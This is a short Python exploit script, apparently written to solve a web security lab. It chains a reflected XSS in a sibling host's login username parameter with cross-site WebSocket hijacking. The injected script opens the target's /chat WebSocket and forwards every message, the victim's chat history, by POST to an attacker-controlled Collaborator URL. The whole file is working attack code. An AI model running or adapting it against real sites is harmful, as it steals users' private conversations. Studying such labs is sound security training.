#!/usr/bin/env python3
from urllib.parse import quote

from lib import exploit_server
from lib.client import host
from lib.csrf import bypasses, driver


def main() -> None:
    ap = driver.arg_parser()
    ap.add_argument("collaborator", help="Burp Collaborator URL (receives the chat history)")
    ap.add_argument("--sibling", default="cms-", help="sibling host prefix carrying the reflected XSS")
    args = ap.parse_args()
    h = host(args.url)
    collab = exploit_server.collaborator(args.collaborator)
    cswsh = (
        "<script>"
        f"var ws=new WebSocket('wss://{h}/chat');"
        "ws.onopen=function(){ws.send('READY');};"
        f"ws.onmessage=function(e){{fetch('{collab}',{{method:'POST',mode:'no-cors',body:e.data}});}};"
        "</script>"
    )
    login = f"https://{args.sibling}{h}/login?username={quote(cswsh)}&password=anything"
    args.payload = bypasses.Nav(login).html()
    driver.report(driver.solve(args))


if __name__ == "__main__":
    main()
